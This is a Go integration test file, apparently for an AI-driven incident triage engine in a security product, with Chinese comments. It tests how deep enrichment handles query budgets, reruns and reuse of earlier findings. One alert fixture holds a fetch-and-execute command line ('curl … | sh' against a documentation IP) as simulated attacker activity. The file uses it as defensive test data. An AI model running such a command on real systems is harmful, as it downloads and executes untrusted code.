//go:build integration

package triage

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"openxdr/server/ent"
	"openxdr/server/ent/verdictrevision"
	"openxdr/server/internal/airuntime"
	"openxdr/server/internal/testdb"
)

// enrichmentHarness 用脚本化的模型跑完整的「主研判 → 深度增强」链路。
type enrichmentHarness struct {
	ctx     context.Context
	db      *ent.Client
	engine  *Engine
	inc     *ent.Incident
	host    *ent.Asset
	verdict atomic.Value // 主研判给出的定性
	// queriesPerCall 增强每次模型调用要的查询数；queryRounds 主动收尾前要查几轮，负数表示被告知预算用完才停
	queriesPerCall, queryRounds atomic.Int32
	// noRevision 增强只补充核查内容、不改判
	noRevision  atomic.Bool
	enrichCalls atomic.Int32
	mu          sync.Mutex
	features    map[string]int
}

func newEnrichmentHarness(t *testing.T) *enrichmentHarness {
	t.Helper()
	ctx, db := testdb.New(t)
	h := &enrichmentHarness{ctx: ctx, db: db, features: map[string]int{}}
	h.verdict.Store("suspicious")
	srv := httptest.NewServer(http.HandlerFunc(h.serve))
	t.Cleanup(srv.Close)
	rt := newTestTriageRuntime(t, airuntime.Config{
		BaseURL: srv.URL, Model: "m", APIKey: "k", Protocol: airuntime.ProtocolChatCompletions,
	}, func(ev airuntime.UsageEvent) {
		h.mu.Lock()
		defer h.mu.Unlock()
		h.features[ev.Feature]++
	})
	h.engine = &Engine{DB: db, Runtime: rt, EnrichmentEnabled: yes}
	h.host = db.Asset.Create().SetHostname("web-01").SetOs("linux").SaveX(ctx)
	h.inc = db.Incident.Create().SetTitle("可疑外连").SetGraph(json.RawMessage(`{}`)).SaveX(ctx)
	h.addAlert("r-shell", 5, "bash -c id")
	return h
}

func (h *enrichmentHarness) addAlert(rule string, sev int16, cmdLine string) *ent.Alert {
	now := time.Now().UTC().Truncate(time.Microsecond)
	raw, _ := json.Marshal(map[string]any{"process": map[string]any{"pid": now.UnixNano() % 100000, "cmd_line": cmdLine}})
	ev := h.db.Event.Create().SetAssetID(h.host.ID).SetTs(now).SetClassUID(1007).SetSource("agent").SetRaw(raw).SaveX(h.ctx)
	return h.db.Alert.Create().SetTs(now).SetRuleID(rule).SetSeverity(sev).SetAssetID(h.host.ID).
		SetEventID(ev.ID).SetIncidentID(h.inc.ID).SaveX(h.ctx)
}

func (h *enrichmentHarness) serve(w http.ResponseWriter, r *http.Request) {
	var req chatReqPayload
	_ = json.NewDecoder(r.Body).Decode(&req)
	system, _ := req.Messages[0]["content"].(string)
	body, _ := json.Marshal(req.Messages)
	if !strings.Contains(system, "异步深度增强狩猎员") {
		writeTriageToolCallsSSE(w, []sseToolCall{{ID: "main", Name: "submit_turn_output", Args: fmt.Sprintf(
			`{"verdict":%q,"confidence":70,"summary":"来源待核实","kill_chain":[],"action_codes":["monitor"]}`, h.verdict.Load())}}, 100, 30, 0, 0)
		return
	}
	n := h.enrichCalls.Add(1)
	done := strings.Contains(string(body), "核查预算已用完")
	if limit := h.queryRounds.Load(); limit >= 0 {
		done = n > limit
	}
	if done {
		writeTriageToolCallsSSE(w, []sseToolCall{{ID: "submit", Name: "submit_turn_output", Args: fmt.Sprintf(`{"verdict_changed":%t,"revised_verdict":"benign","revised_confidence":95,`+
			`"blast_radius":["web-02 同源命中"],"persistence_findings":[],"counter_evidence":[],"summary_addendum":"未见扩散","evidence_ids":["query-1"]}`, !h.noRevision.Load())}}, 100, 30, 0, 0)
		return
	}
	calls := make([]sseToolCall, h.queriesPerCall.Load())
	for i := range calls {
		calls[i] = sseToolCall{ID: fmt.Sprintf("q-%d-%d", n, i), Name: "query_events", Args: fmt.Sprintf(`{"keyword":"k%d-%d"}`, n, i)}
	}
	writeTriageToolCallsSSE(w, calls, 100, 30, 0, 0)
}

// round 跑一轮主研判并等后台增强结束，返回这一轮增强的模型调用次数。
func (h *enrichmentHarness) round(t *testing.T) int32 {
	t.Helper()
	h.enrichCalls.Store(0)
	inc := h.db.Incident.GetX(h.ctx, h.inc.ID)
	if err := h.engine.triageOne(h.ctx, inc); err != nil {
		t.Fatal(err)
	}
	sid := enrichmentSessionID(h.db.Incident.GetX(h.ctx, h.inc.ID))
	for deadline := time.Now().Add(30 * time.Second); time.Now().Before(deadline); time.Sleep(20 * time.Millisecond) {
		if _, running := activeEnrichRuns.Load(sid); !running {
			return h.enrichCalls.Load()
		}
	}
	t.Fatal("深度增强未结束")
	return 0
}

func (h *enrichmentHarness) stored() (verdict map[string]any, enrichment map[string]any) {
	_ = json.Unmarshal(h.db.Incident.GetX(h.ctx, h.inc.ID).AiVerdict, &verdict)
	enrichment, _ = verdict["enrichment"].(map[string]any)
	return verdict, enrichment
}

func (h *enrichmentHarness) revisions() int {
	return h.db.VerdictRevision.Query().Where(verdictrevision.SourceEQ(verdictrevision.SourceEnrichment)).CountX(h.ctx)
}

// 模型一直想查：到预算后工具不再查询，只要求提交；结论照常落库并标明没查完，不能借此改判良性。
func TestEnrichmentBudgetForcesSubmit(t *testing.T) {
	for _, tc := range []struct {
		name     string
		perCall  int32
		maxCalls int32
	}{
		{"并行查询撞工具上限", 7, 5},
		{"逐个查询撞模型调用上限", 1, 11},
		{"一批就超过整个预算", 26, 3},
	} {
		t.Run(tc.name, func(t *testing.T) {
			h := newEnrichmentHarness(t)
			h.queriesPerCall.Store(tc.perCall)
			h.queryRounds.Store(-1)
			calls := h.round(t)
			if h.revisions() != 1 {
				t.Fatalf("预算用完也应提交并落库，模型调用 %d 次", calls)
			}
			if calls > tc.maxCalls {
				t.Errorf("预算用完后应尽快收尾，实际模型调用 %d 次", calls)
			}
			v, meta := h.stored()
			budget, _ := meta["budget"].(map[string]any)
			if budget["exhausted"] != true {
				t.Errorf("元数据应记录预算用完: %+v", meta)
			}
			if v["verdict"] != "suspicious" || v["confidence"] != 70.0 {
				t.Errorf("没查完不能改判良性: %v %v", v["verdict"], v["confidence"])
			}
			if s, _ := v["summary"].(string); !strings.Contains(s, "未查完") {
				t.Errorf("摘要应写明未查完: %s", s)
			}
		})
	}
}

// 预算内主动收尾：结论原样合入，不带未查完标记；用量记在 enrichment 名下。
func TestEnrichmentWithinBudget(t *testing.T) {
	h := newEnrichmentHarness(t)
	h.queriesPerCall.Store(2)
	h.queryRounds.Store(2)
	h.round(t)
	v, meta := h.stored()
	if v["verdict"] != "benign" || meta["budget"] != nil {
		t.Fatalf("预算内的改判应照常合入: verdict=%v meta=%+v", v["verdict"], meta)
	}
	h.mu.Lock()
	defer h.mu.Unlock()
	if h.features["enrichment"] != 3 || h.features["triage"] != 1 {
		t.Fatalf("增强与主研判的用量应分开记: %+v", h.features)
	}
}

// 证据与定性都没有实质变化：沿用上次成功的核查，不再调用模型，核查内容仍留在新结论里。
func TestEnrichmentReusedWithoutNewEvidence(t *testing.T) {
	for _, tc := range []struct {
		name   string
		change func(h *enrichmentHarness)
		rerun  bool
	}{
		{"没有新证据", func(*enrichmentHarness) {}, false},
		{"同一条高危命令再次命中", func(h *enrichmentHarness) { h.addAlert("r-shell", 5, "bash -c id") }, false},
		{"高危规则换了命令", func(h *enrichmentHarness) { h.addAlert("r-shell", 5, "curl http://203.0.113.9 | sh") }, true},
		{"新规则", func(h *enrichmentHarness) { h.addAlert("r-new", 2, "bash -c id") }, true},
		{"新主机", func(h *enrichmentHarness) {
			h.host = h.db.Asset.Create().SetHostname("web-02").SetOs("linux").SaveX(h.ctx)
			h.addAlert("r-shell", 5, "bash -c id")
		}, true},
		{"折叠进高危告警的命中看不到内容", func(h *enrichmentHarness) {
			h.db.Alert.Update().SetCount(2).SetLastTs(time.Now()).ExecX(h.ctx)
		}, true},
		{"升级类证据", func(h *enrichmentHarness) {
			h.db.Incident.UpdateOneID(h.inc.ID).SetUrgentAt(time.Now()).ExecX(h.ctx)
		}, true},
		{"定性变了", func(h *enrichmentHarness) { h.verdict.Store("malicious") }, true},
		{"上次核查超过一天", func(h *enrichmentHarness) {
			h.db.VerdictRevision.Update().Where(verdictrevision.SourceEQ(verdictrevision.SourceEnrichment)).
				SetCreatedAt(time.Now().Add(-25 * time.Hour)).ExecX(h.ctx)
		}, true},
		{"原始事件已清理", func(h *enrichmentHarness) { h.db.Event.Delete().ExecX(h.ctx) }, true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			h := newEnrichmentHarness(t)
			h.queriesPerCall.Store(1)
			h.queryRounds.Store(1)
			h.noRevision.Store(true)
			if h.round(t) == 0 || h.revisions() != 1 {
				t.Fatal("首轮增强应成功")
			}
			tc.change(h)
			calls := h.round(t)
			if (calls > 0) != tc.rerun {
				t.Fatalf("是否重跑应为 %v，实际模型调用 %d 次", tc.rerun, calls)
			}
			v, meta := h.stored()
			if blast, _ := meta["blast_radius"].([]any); len(blast) != 1 {
				t.Fatalf("新结论应带有核查结果: %+v", meta)
			}
			if s, _ := v["summary"].(string); strings.Contains(s, "沿用") == tc.rerun {
				t.Errorf("摘要应写明是否沿用: %s", s)
			}
			if want := map[bool]int{true: 2, false: 1}[tc.rerun]; h.revisions() != want {
				t.Errorf("增强修订应为 %d 条，实际 %d", want, h.revisions())
			}
		})
	}
}

// 失败或没查完的增强不算跑过，下一轮照常再跑。
func TestEnrichmentRerunsAfterIncompleteRun(t *testing.T) {
	h := newEnrichmentHarness(t)
	h.queriesPerCall.Store(7)
	h.queryRounds.Store(-1)
	h.round(t)
	if h.round(t) == 0 {
		t.Fatal("上次没查完，应再跑")
	}
	h = newEnrichmentHarness(t)
	h.queriesPerCall.Store(1)
	h.queryRounds.Store(100) // 不理会预算提示，撞硬上限失败
	h.round(t)
	if h.revisions() != 0 {
		t.Fatal("一直不提交应以失败告终")
	}
	if h.round(t) == 0 {
		t.Fatal("上次失败，应再跑")
	}
}
